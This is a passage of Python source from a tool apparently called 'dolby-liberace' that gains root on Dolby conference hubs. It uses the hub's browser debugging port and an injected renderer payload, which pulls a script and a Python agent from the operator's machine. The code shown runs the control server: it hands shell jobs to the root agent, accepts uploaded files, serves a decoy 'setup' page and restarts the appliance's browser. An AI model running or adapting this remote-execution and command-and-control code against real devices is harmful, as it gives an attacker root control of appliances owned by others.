    identically while running a command line from another run.
    """
    import json as _json
    import urllib.request

    try:
        with urllib.request.urlopen("http://%s:%d/json/version" % (host, cdp_port),
                                    timeout=timeout) as f:
            got = _json.loads(f.read().decode("utf-8", "replace"))
    except Exception:
        return None
    ws = got.get("webSocketDebuggerUrl") or ""
    if "/devtools/browser/" in ws:
        return ws.rsplit("/", 1)[-1] or None
    # A build that names no browser websocket still answers this, and then
    # the version string is all there is to go on. Better than nothing: it
    # at least changes when the firmware does.
    return got.get("Browser") or None


def has_page(host, cdp_port=9222, timeout=5.0):
    """Does the hub's browser have any page open?

    A page means a renderer, and a renderer is the only thing that runs the
    payload. An empty list here, with the port open, is the exact state in
    which nothing will ever happen however long anybody waits.
    """
    import json as _json
    import urllib.request

    try:
        with urllib.request.urlopen("http://%s:%d/json/list" % (host, cdp_port),
                                    timeout=timeout) as f:
            return bool(_json.loads(f.read().decode("utf-8", "replace")))
    except Exception:
        return False


def open_port_lines(port):
    """How to let tcp/<port> in, on whichever system this is."""
    if sys.platform.startswith("win"):
        return ["allow it through Windows Defender Firewall on private networks, or in "
                "an admin PowerShell:",
                '  New-NetFirewallRule -DisplayName dolby-liberace -Direction Inbound '
                '-Protocol TCP -LocalPort %d -Action Allow' % port]
    return ["open it with whichever one this machine uses:",
            "  sudo ufw allow %d/tcp" % port,
            "  sudo firewall-cmd --add-port=%d/tcp" % port,
            "  sudo iptables -I INPUT -p tcp --dport %d -j ACCEPT" % port]


def why_nothing_came_back(where, port, hub_answers=None, software=None, stages=(),
                          drew=0, ran=0, rendered=(), cmdline=None):
    """Both reasons the agent never arrived, and which the evidence favours.

    Zero fetches means either this machine cannot be reached on tcp/<port>, or
    the payload never ran on the hub. Saying "it is the firewall" when it is
    not sends people to check something already correct, so this says what is
    known and what it implies rather than picking one.
    """
    if ran and not stages:
        return [
            "the hub fetched the script, so the payload DID run and the network "
            "is fine - but none of the script's own marks came back.",
            "that means the script started and stopped early. Every download "
            "in it goes through one program or another, so a firmware with "
            "none of them looks exactly like this.",
            "`probe --only plain` lists what that unit could download with, "
            "and reads its trace file; send that report.",
        ]
    if drew and not stages:
        out = ["the hub fetched the page this tool lent it %d time(s), so it can "
               "reach this computer and tcp/%d is not the problem." % (drew, port)]
        if "js" in rendered:
            out += [
                "JavaScript from that page RAN on the hub, so a renderer "
                "exists. Two things do that, and they need opposite work:",
                "  1. our shell ran, could not download, and handed the "
                "process back - the prefix works and the transport does not",
                "  2. this firmware never applied the prefix, and that is an "
                "ordinary renderer",
                "the trace file in /tmp tells them apart, and the browser's "
                "own command line says which switches survived. Both are read "
                "a few lines further down this run.",
            ]
        elif "page" in rendered:
            out += [
                "something parsed the page but no JavaScript ran, so whatever "
                "loaded it is not a live renderer.",
            ]
        else:
            out += [
                "but nothing in that page ever came back - no image, no "
                "JavaScript - so the browser asked for it and nothing ever "
                "parsed it. That is what a browser whose renderers die looks "
                "like: the fetch is made by the browser process, and the "
                "parsing needs a renderer.",
            ]
        if cmdline:
            out.append("the browser says it was started with: %s" % cmdline[:400])
        return out
    if stages:
        return [
            "the payload DID run on the hub (%d marks), and the hub reached this "
            "machine to say so - so the network is fine and tcp/%d is open."
            % (len(stages), port),
            "what is not happening is the agent starting. It is a Python script "
            "run as `python3 /tmp/.dvh-agent`, so the likely causes are no "
            "python3 on this firmware, or it starting and dying.",
            "`diagnose` records this; send that file.",
        ]
    lines = ["nothing has come back from the hub, so the agent has not run. "
             "Two things cause that:"]
    lines.append("  1. this machine cannot be reached on tcp/%d" % port)
    lines.append("  2. the payload did not run on the hub")
    if hub_answers:
        lines += [
            "the hub answers its own control channel, so it is alive and this "
            "computer can reach it - which makes 2 more likely than 1, though "
            "reaching the hub proves nothing about the hub reaching us.",
        ]
        if software:
            lines.append("its software is %s; the payload is known to work on 5.0.3.436, "
                         "and newer builds may not allow it." % software)
    else:
        lines.append("the hub is not answering its control channel either, so it may "
                     "simply not be up yet.")
    lines.append("for 1, the hub has to reach %s:" % where)
    lines += open_port_lines(port)
    lines.append("inbound tcp/%d is the only port that has to be open; everything else "
                 "is outbound to the unit." % port)
    return lines


class _Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.0"
    server_version = "dvh/1"

    def log_message(self, *a):
        pass

    @property
    def ctl(self):
        return self.server.ctl

    def _send(self, body, ctype="text/plain", code=200, cors=True):
        if isinstance(body, str):
            body = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        try:
            self.wfile.write(body)
        except OSError:
            pass

    @property
    def runid(self):
        return self.headers.get("X-Dvh-Run") or ""

    def do_GET(self):
        peer = self.client_address[0]
        path = self.path.split("?", 1)[0]
        if path == "/a":
            self.ctl.agent_fetches += 1
            self.ctl.note("%s fetched the agent" % peer)
            self._send(self.ctl.agent_source(), "text/x-python")
        elif path == "/job":
            self._send(self.ctl.take_job(peer, self.runid), "application/json")
        elif path.startswith("/f/"):
            name = os.path.basename(path[3:])
            full = os.path.join(self.ctl.servedir, name)
            if not os.path.isfile(full):
                self._send("no such file", code=404)
                return
            with open(full, "rb") as f:
                data = f.read()
            self.ctl.note("%s downloaded %s (%s)" % (peer, name, util.human(len(data))))
            self._send(data, "application/octet-stream")
        elif path == "/p":
            # The Python a firmware with none borrows. Read out of the
            # bundle only when a unit asks, which is the one time moving
            # ten megabytes is worth it.
            self.ctl.python_fetches += 1
            try:
                blob = blobs.read(HUB_PYTHON)
            except SystemExit:
                self._send("no python in this build", code=404)
                return
            self.ctl.note("%s fetched the Python this tool carries (%s)"
                          % (peer, util.human(len(blob))))
            self._send(blob, "application/octet-stream")
        elif path == "/s":
            # the real script: the switch only has room to fetch this
            self.ctl.script_fetches += 1
            if self.ctl.script_fetches == 1:
                util.ok("the hub fetched the script, so the payload is running on it")
            self.ctl.note("%s fetched the script - the payload is running" % peer)
            self._send(self.ctl.run_script(), "text/plain")
        elif path.startswith("/m/"):
            # The whole request, not just the path: a marker carries the
            # unit's own words for why it stopped in its query string, and on
            # the firmware that needs them there is nothing else able to read
            # the file they came from.
            self.ctl.mark(peer, path, self.path)
            self._send("ok")
        elif path == "/oob":
            # Something for an un-set-up hub to draw. Drawing it is the whole
            # point: it makes the browser spawn a renderer, and the renderer
            # is what runs the payload.
            self.ctl.oob_fetches += 1
            if self.ctl.oob_fetches == 1:
                util.ok("the hub fetched the page we lent it, so it can reach this "
                        "computer; whether anything is rendering it follows")
            self.ctl.note("%s fetched the setup page" % peer)
            # The page reports what it reached. An <img> load means something
            # parsed the HTML; the fetch means JavaScript ran, and JavaScript
            # only runs in a renderer - which is the thing the payload needs
            # and the thing we cannot otherwise see.
            self._send(
                "<!doctype html><title>setup</title>"
                "<body style='background:#111;color:#ccc;font:16px sans-serif'>"
                "<p>Configuring this unit. You can close this.</p>"
                "<img src='/m/page' width='1' height='1' alt=''>"
                "<script>fetch('/m/js').catch(function(){"
                "new Image().src='/m/js';});</script>",
                "text/html")
        elif path == "/ping":
            self._send("ok")
        else:
            self._send("", code=404)

    def do_POST(self):
        peer = self.client_address[0]
        path = self.path.split("?", 1)[0]
        n = int(self.headers.get("Content-Length") or 0)
        body = b""
        while len(body) < n:
            chunk = self.rfile.read(min(1 << 20, n - len(body)))
            if not chunk:
                break
            body += chunk
        if path == "/hello":
            try:
                self.ctl.on_hello(peer, json.loads(body.decode("utf-8")), self.runid)
            except ValueError:
                self.ctl.note("%s sent an unreadable hello" % peer)
        elif path.startswith("/result/"):
            # The run id too. Ids restart at 1 in every run and this needed
            # none, so the agent of an interrupted run - finishing a long job
            # minutes later - answered the NEW run's job of the same number.
            # In a real run job 3 is `cat <switch file>`, the read that
            # decides whether a unit is clean.
            self.ctl.on_result(path[len("/result/"):], body, self.runid)
        elif path.startswith("/upload/"):
            if self.runid != self.ctl.runid:
                self.ctl.note("refusing an upload from an agent of another run")
                self._send("not yours", code=403)
                return
            name = os.path.basename(path[len("/upload/"):])
            dest = os.path.join(self.ctl.uploaddir, name)
            with open(dest, "wb") as f:
                f.write(body)
            self.ctl.note("%s uploaded %s (%s)" % (peer, name, util.human(len(body))))
            self.ctl.uploads[name] = dest
        self._send("ok")

    def do_OPTIONS(self):
        """Answer a preflight, so a page on the unit can post us a file.

        A `file://` page posting a binary here is cross-origin. A post with no
        content type needs no preflight, but a browser that sends one anyway
        would have it refused, and the file with it.
        """
        self.send_response(200)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "POST, GET, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "*")
        self.send_header("Content-Length", "0")
        self.end_headers()


class _Server(ThreadingHTTPServer):
    """One hub's control server, and only one.

    `allow_reuse_address` is off on purpose. With it on - which is the default -
    a second server asking for a port that is already serving binds it anyway,
    and then two runs share a port: each agent's requests land on whichever
    server accepts first, the runid check tells the wrong agent to stand down,
    and both runs break. Off, the second bind fails and the caller steps to the
    next port, which is what keeps several units apart.
    """

    allow_reuse_address = False
    daemon_threads = True


class Control:
    """HTTP control channel to the on-hub agent."""

    def __init__(self, hub_host, port=8399, servedir=None, uploaddir=None, bind="0.0.0.0",
                 tries=20, runid=None, prefer=None):
        self.hub_host = hub_host
        self.advertise = local_ip(hub_host)
        self.servedir = servedir or os.getcwd()
        self.uploaddir = uploaddir or os.getcwd()
        self.uploads = {}
        self.facts = None
        # What to start a helper on the hub with. A firmware with no
        # interpreter of its own runs the agent under the one this tool
        # carries, through the loader it does have, and `python3` is then not
        # a command at all - so the agent says what works and everything that
        # shells out to the hub uses that.
        self.python = "python3"
        self.hello_at = None
        # whether the hub ever reached us at all. The difference between
        # 'it could not connect' and 'it connected and then went wrong' is
        # the difference between a blocked port and a real fault.
        self.agent_fetches = 0
        # the hub loading the page we lent it, and the hub fetching the real
        # script: both are the hub opening a connection to this computer, and
        # both say how far it got
        self.oob_fetches = 0
        self.script_fetches = 0
        self.python_fetches = 0
        # Send the Python this tool carries even to a unit that has one of
        # its own. The only way to prove that delivery on hardware, since
        # the unit it exists for is somebody else's.
        self.bring_python = False
        # what the lent page itself reported: it being parsed, and JavaScript
        # running in it. Kept apart from `stages`, which is the payload's own
        # progress - one is the hub drawing something, the other is our code
        # running as root, and reading the first as the second would be the
        # worst thing this tool could say.
        self.page_marks = []
        # how far the payload's own script got, as it reports each step
        self.stages = []
        # the mark that said the script had stopped trying, if one came, when
        # it came, and when the last mark that meant progress arrived
        self.gave_up = None
        self.gave_up_at = None
        self.last_progress = None
        # whether the long speech about opening a port has been said. It is
        # the same speech every time and a run does several waits, so saying
        # it per wait buried everything else in it.
        self.hinted = False
        # The id identifies the agent this tool is driving on THIS hub, not one
        # invocation of it: a later command has to recognise the agent an earlier
        # one left running, or it would tell it to stand down and go through the
        # CLI all over again. The caller passes the id it keeps per hub.
        self.runid = runid or uuid.uuid4().hex[:12]
        self._strangers = set()
        self._lock = threading.Lock()
        self._queue = []
        self._results = {}
        self._next_id = 1
        # the machine this runs on is often shared, so step past a busy port
        last = None
        # `prefer` is the port an agent already on the hub is polling, which
        # is worth one try before the ordinary scan; everything after it
        # starts from the base port again so the choice does not drift
        # upwards run after run as ports sit in TIME_WAIT.
        order = ([prefer] if prefer and prefer != port else []) + \
            list(range(port, port + max(tries, 1)))
        for candidate in order:
            try:
                self.httpd = _Server((bind, candidate), _Handler)
                self.port = candidate
                break
            except OSError as e:
                last = e
        else:
            raise OSError("no free port in %d..%d (%s)" % (port, port + tries - 1, last))
        if self.port != port:
            util.warn("port %d was busy, using %d" % (port, self.port))
        self.httpd.ctl = self
        self.httpd.daemon_threads = True
        self._thread = threading.Thread(target=self.httpd.serve_forever, daemon=True)

    # ---- lifecycle ------------------------------------------------------
    def __enter__(self):
        self._thread.start()
        util.info("control server on %s:%d (hub reaches us at %s)"
                  % (self.httpd.server_address[0], self.port, self.advertise))
        return self

    def __exit__(self, *exc):
        self.httpd.shutdown()
        self.httpd.server_close()
        return False

    def note(self, msg):
        util.debug(msg)

    def agent_source(self):
        src = blobs.read("hub", "agent.py").decode("utf-8")
        return (src.replace("__SERVER__", "http://%s:%d" % (self.advertise, self.port))
                   .replace("__HUBID__", self.hub_host)
                   .replace("__RUNID__", self.runid))

    def run_script(self):
        return run_script(self.advertise, self.port,
                          bring_python=self.bring_python)

    def payload(self, cdp_port=9222, gui=GUI_BINARY, shape="renderer",
                flag_path=FLAG_PATH, fetch=FETCH_ORDER[0]):
        return payload(self.advertise, self.port, cdp_port=cdp_port, gui=gui,
                       shape=shape, flag_path=flag_path, fetch=fetch)

    # ---- agent side -----------------------------------------------------
    STAND_DOWN = json.dumps({"op": "exit", "id": -1, "rm": []})

    def take_job(self, peer, runid=""):
        # An agent left over from an earlier run polls this server too, and it
        # would otherwise take a job and then be restarted in the middle of it.
        # Each run has its own id, baked into the agent it serves, so anything
        # else is told to go away.
        if runid != self.runid:
            with self._lock:
                if peer not in self._strangers:
                    self._strangers.add(peer)
                    util.warn("an agent that is not ours is polling from %s; telling it "
                              "to stop" % peer)
            return self.STAND_DOWN
        with self._lock:
            if not self._queue:
                return ""
            return json.dumps(self._queue.pop(0))

    def on_result(self, job_id, body, runid=""):
        if runid != self.runid:
            util.warn("ignoring a job result from an agent of another run")
            return
        with self._lock:
            try:
                self._results[int(job_id)] = json.loads(body.decode("utf-8"))
            except (ValueError, TypeError):
                self._results[int(job_id)] = {"ok": False, "error": "unreadable result"}

    def note_python(self, facts):
        """Keep the interpreter the agent says it is running under."""
        if isinstance(facts, dict) and facts.get("python"):
            if facts["python"] != self.python:
                util.debug("the hub's helpers run as %r" % facts["python"])
            self.python = facts["python"]

    def on_hello(self, peer, facts, runid=""):
        if runid != self.runid:
            util.debug("ignoring a hello from an agent of an earlier run (%s)" % peer)
            return
        self.note_python(facts)
        self.facts = facts
        self.hello_at = time.time()
        util.ok("agent checked in from %s as uid %s (%s)"
                % (peer, facts.get("uid"), facts.get("cpu", "unknown cpu")))

    # ---- tool side ------------------------------------------------------
    HINT_AFTER = 25          # seconds of silence that mean the firewall
    SAY_EVERY = 30           # so the terminal does not look dead
    # three fetches of the lent page with nothing rendering it is already
    # conclusive, and the run used to sit for another ten minutes
    NOT_RENDERING_AFTER = 90
    # How long after the last mark that meant progress to keep waiting
    # whatever the caller asked for. Ten megabytes of interpreter over the
    # unit's network, thirty unpacked into a tmpfs and then started: on
    # K0008009 that whole sequence took 38 s, and a unit slower than that one
    # must not have the wait run out underneath it.
    PROGRESS_GRACE = 180
    # And how far it may be pushed out in total. A unit whose browser restarts
    # the renderer every few seconds runs the script again every time and
    # sends the same progress mark again, so following the marks alone follows
    # them for ever - that unit's own log calls it "Rendering Process has
    # terminated". Twice the grace is more than any real sequence has taken
    # and is still an end.
    PROGRESS_CEILING = 2 * PROGRESS_GRACE

    def wait_hello(self, timeout=240, since=None, hint_after=None):
        """Block until the agent checks in. Returns its facts, or None.

        Waiting here in silence is what a blocked port looks like, so this says
        what it is seeing. If nothing has even fetched the agent after
        `hint_after` seconds, the hub cannot open a connection to us and the
        way to fix that is printed there and then - the run keeps waiting, in
        case the network is merely slow, but the person watching is told.
        """
        hint_after = self.HINT_AFTER if hint_after is None else hint_after
        started = time.time()
        deadline = started + timeout
        hinted = self.hinted
        said_dead = False
        said = started
        stretched = False
        while time.time() < deadline:
            if self.hello_at and (since is None or self.hello_at > since):
                return self.facts
            # The unit itself has said it stopped trying. Nothing arrives
            # after that mark, so waiting on is time spent on a decision
            # already made - and the caller's next move (restart the browser,
            # restart the unit) cannot mend what this says is wrong.
            #
            # Only a mark from this attempt, though. It used to be believed
            # for the rest of the run, so a reboot, a re-arm or another shape
            # all began with the answer already decided and returned at once.
            if self.gave_up and (since is None or self.gave_up_at is None
                                 or self.gave_up_at > since):
                util.warn("the hub says it gave up (%s), so there is nothing "
                          "left to wait for" % self.gave_up)
                return None
            if self.last_progress is not None:
                end = min(self.last_progress + self.PROGRESS_GRACE,
                          started + timeout + self.PROGRESS_CEILING)
                if end > deadline:
                    deadline = end
                    if not stretched:
                        stretched = True
                        util.info("the payload is working on it, so the wait "
                                  "follows what it reports rather than the "
                                  "clock")
            waited = time.time() - started
            if not hinted and waited >= hint_after and not self.reached_us():
                hinted = self.hinted = True
                for i, line in enumerate(self.nothing_back()):
                    (util.warn if i == 0 else util.info)(line)
                util.info("still waiting, in case it is only slow")
            elif (not said_dead and waited >= self.NOT_RENDERING_AFTER
                  and self.oob_fetches >= 3 and not self.page_marks):
                said_dead = True
                util.warn("the hub has fetched our page %d times and not once "
                          "rendered it - no image, no JavaScript came back. So "
                          "nothing on this unit is drawing it, and a renderer "
                          "command prefix has nothing to attach to."
                          % self.oob_fetches)
                util.info("that is what is being checked by whatever fetches the "
                          "address every 15 seconds; its browser never gets as "
                          "far as a page.")
                util.info("the unit will say why itself: run `dolby-liberace "
                          "syslog %s` and send that file." % self.hub_host)
                util.info("still waiting, in case this unit is only slow")
            elif time.time() - said >= self.SAY_EVERY:
                said = time.time()
                util.info("still waiting for the hub to call back (%ds)" % waited)
            time.sleep(1.0)
        return None

    def forget_marks(self):
        """Start listening afresh, because the payload has been armed again.

        The counters stay - they answer the firewall question for the whole
        run - but what the script last said about itself belongs to the
        payload that said it.
        """
        with self._lock:
            self.gave_up = self.gave_up_at = None
            self.last_progress = None

    def progress(self):
        """What the hub has fetched and said so far, as one comparable tuple.

        Taken before a payload is written and compared after it, because all
        three are counted for the whole run: a second attempt would otherwise
        read the first one's fetches as its own and skip the one thing that
        mends it.
        """
        return (self.script_fetches, self.agent_fetches, len(self.stages),
                self.python_fetches)

    def reached_us(self):
        """Has the hub opened any connection to this computer at all?

        Anything it fetched answers the firewall question, so the hint about
        opening a port is worse than useless once one of these has arrived.
        """
        return bool(self.agent_fetches or self.oob_fetches or self.script_fetches
                    or self.stages or self.page_marks)

    def mark(self, peer, path, full=None):
        """A stage mark from the payload: /m/<stage>[?what the unit said].

        Only sent once, after the agent is downloaded. Its value is that it
        arrives at all: the hub ran our script and reached this machine - and
        for the marks that mean something stopped, the query string carries
        the firmware's own sentence about it, with everything but letters,
        digits and `._-` turned into underscores on the way.
        """
        meaning = STAGE_SAYS
        page = {
            "page": "the hub's browser PARSED our page, so it really is "
                    "rendering it and not just checking the address",
            "js": "JavaScript RAN in the hub's browser, so a renderer exists. "
                  "That alone does not say whether it got there through our "
                  "shell: with the prefix applied it could not have got there "
                  "any other way, and with the prefix ignored it never touched "
                  "it. The trace file in /tmp is what tells those apart",
        }
        stage = path.strip("/").split("/")[-1]
        detail = ""
        if full and "?" in full:
            detail = full.split("?", 1)[1][:300].strip()
        with self._lock:
            if stage in page:
                first = stage not in self.page_marks
                self.page_marks.append(stage)
            else:
                first = stage not in [s for s, _ in self.stages]
                self.stages.append((stage, detail))
                if stage in PROGRESS_STAGES:
                    self.last_progress = time.time()
                    # The browser starts its GPU process and its renderers
                    # together and every one of them runs the script, so one
                    # of them giving up says nothing about the one that is
                    # getting somewhere. A mark that means progress is proof
                    # the script has not stopped, whatever was said before.
                    if self.gave_up:
                        util.debug("%s arrived after %s, so something is still "
                                   "working on it" % (stage, self.gave_up))
                        self.gave_up = self.gave_up_at = None
                if stage in TERMINAL_STAGES:
                    self.gave_up = stage
                    self.gave_up_at = time.time()
        if not first:
            return
        # `nopython` used to print as a failure. On WAE 67 it is the normal
        # path - that firmware ships no interpreter at all - and the next
        # thing the run does is send the one it carries, so a red XX there
        # reads like something has gone wrong in a run that is going fine.
        # The marks that really mean it stopped are the terminal ones.
        say = (util.warn if stage in TERMINAL_STAGES
               else util.info if stage == "nopython" else util.ok)
        say("the hub says: %s" % (page.get(stage) or meaning.get(stage, stage)))
        if detail:
            util.warn("and in its own words: %s" % detail)

    def page_please(self, host, cdp_port=9222):
        """Ask the browser itself for a page. Changes nothing on the unit.

        Both routes are the browser's own: the DevTools HTTP one, which real
        Chrome answers and CEF answers with a 500, and the browser-level
        websocket, which CEF does support. Kept apart from the rest of
        `spawn_renderer_on` because those are method calls on somebody's
        appliance - and on WAE 67 a restart asked for while a browser is
        coming up leaves two of them fighting over the debugging port, after
        which the live one has none.
        """
        if has_page(host, cdp_port):
            # Nothing to do. Waking and restarting a unit that is already
            # drawing is a method call on somebody's appliance for no reason -
            # the hub logs it as WAKE SYSTEM - and a restart it does not need
            # can cost it its debugging port.
            util.debug("the browser already has a page, so nothing needs "
                       "starting")
            return True
        if spawn_renderer(host, cdp_port):
            return True
        # The browser's own websocket, before anything that depends on the
        # hub's software behaving: this needs no app, no settings and no setup.
        ok, said = create_target(host, cdp_port)
        if ok:
            util.ok("the browser made a page when asked over its debugger "
                    "websocket (%s) - that is a renderer, which runs the payload"
                    % said)
            return True
        util.info("the browser would not make a page on request: %s" % said)
        return False

    def spawn_renderer_on(self, host, cdp_port=9222):
        """Get a renderer to exist, so there is something to prefix.

        Ways in order of how little they disturb the unit: the browser's own
        two first, then waking the unit. A hub with no screen or in power
        saving draws nothing, and a browser with nothing drawn has no
        renderer - which is the state found on a unit where the payload never
        ran. `wake` is what happens when somebody walks into the room.
        """
        if self.page_please(host, cdp_port):
            return True
        from . import dapi
        if not dapi.reachable(host, timeout=3.0):
            return False
        # In order of how little they disturb the unit. Each is a method call,
        # not a stored setting: a reboot undoes anything they do.
        # `startWale` and `restartWale` are alternatives, never a sequence.
        # On WAE 72 `startWale` is a no-op when the browser is already up; on
        # WAE 67 it starts a second one, and `restartWale` then a third.
        # Measured on K0005169: three wal-e instances at once, fighting over
        # the debugging port - `bind() returned an error, errno=98: Address
        # already in use` and `Cannot start http server for devtools`, which
        # leaves the one live browser with no debugging port at all.
        #
        # Nothing here noticed, because the check between the calls is
        # `has_page`, and on that firmware /json/list is refused outright, so
        # it answers False whatever the browser is doing.
        tried = []
        for obj, method, why in (
                ("device", "wake", "in case it was asleep"),
                ("appManager", "restartWale", "in case its app died or was never "
                                              "started - a unit was found reporting "
                                              "App.Status NOT_APPLICABLE, meaning no "
                                              "app at all")):
            try:
                with dapi.Dapi(host, timeout=15.0) as d:
                    d.call(obj, method)
                tried.append(method)
                util.info("called %s.%s, %s" % (obj, method, why))
            except Exception as e:
                util.debug("%s.%s did not go through: %s" % (obj, method, e))
            if has_page(host, cdp_port):
                util.ok("the hub's browser has a page now, so a renderer can run "
                        "the payload")
                return True
        if "restartWale" not in tried:
            # only if the restart itself was refused, and only then: this is
            # the call that makes a second browser on the older firmware
            try:
                with dapi.Dapi(host, timeout=15.0) as d:
                    d.call("appManager", "startWale")
                tried.append("startWale")
                util.info("the restart was refused, so its app was started instead")
            except Exception as e:
                util.debug("appManager.startWale did not go through: %s" % e)
        return bool(tried)

    def nothing_back(self):
        """Why nothing has come back, worked out fresh at the moment of asking.

        Whether the hub answers its control channel is checked here rather than
        remembered, because it changes while a run is going - the service that
        serves it starts late - and the answer is only useful if it is current.
        """
        software = None
        answers = False
        try:
            from . import dapi
            answers = dapi.reachable(self.hub_host, timeout=3.0)
            if answers:
                with dapi.Dapi(self.hub_host, timeout=8.0) as d:
                    software = d.info().get("software")
        except Exception:
            pass
        return why_nothing_came_back("%s:%d" % (self.advertise, self.port),
                                     self.port, hub_answers=answers,
                                     software=software, stages=list(self.stages),
                                     drew=self.oob_fetches,
                                     ran=self.script_fetches,
                                     rendered=list(self.page_marks),
                                     cmdline=browser_command_line(self.hub_host))

    def call(self, op, timeout=300, **kw):
        """Queue one job and wait for its result."""
        with self._lock:
            job_id = self._next_id
            self._next_id += 1
            job = dict(kw)
            job["op"] = op
            job["id"] = job_id
            self._queue.append(job)
        deadline = time.time() + timeout
        while time.time() < deadline:
            with self._lock:
                res = self._results.pop(job_id, None)
            if res is not None:
                if op == "facts":
                    self.note_python(res)
                return res
            time.sleep(0.3)
        # Take it out of the queue on the way out. A job left there is handed
        # to the next agent that polls - which on a unit whose agent is slow
        # to arrive means a command running minutes after the run gave up on
        # it, with nothing reading the result.
        with self._lock:
            self._queue = [j for j in self._queue if j.get("id") != job_id]
        raise TimeoutError("the agent did not answer job %d (%s) in %ds" % (job_id, op, timeout))

    def sh(self, cmd, timeout=300, check=True):
        res = self.call("sh", timeout=timeout, cmd=cmd, limit=max(timeout - 15, 20))
        if res.get("timeout"):
            # A job that ran out of time came back as ordinary partial output
            # with no marker, so `clear_payload` read it as "no payload file
            # to remove".
            raise RuntimeError("the hub did not finish %r in time" % cmd[:60])
        if check and (not res.get("ok") or res.get("rc") not in (0, None)):
            raise RuntimeError("hub command failed (rc=%s): %s\n%s"
                               % (res.get("rc"), cmd, res.get("out", res.get("error", ""))))
        return res.get("out", "")

    def alive(self):
        # an idle agent backs its polling off to ten seconds, and it retries a
        # failed poll, so give it comfortably more than that to answer
        try:
            res = self.call("facts", timeout=45)
            return res.get("ok") and res.get("uid") == 0
        except TimeoutError:
            return False

    def stop_agent(self, rm=(), timeout=90):
        """Last job: remove our files and exit. Returns what the agent removed."""
        try:
            return self.call("exit", timeout=timeout, rm=list(rm))
        except TimeoutError:
            return None
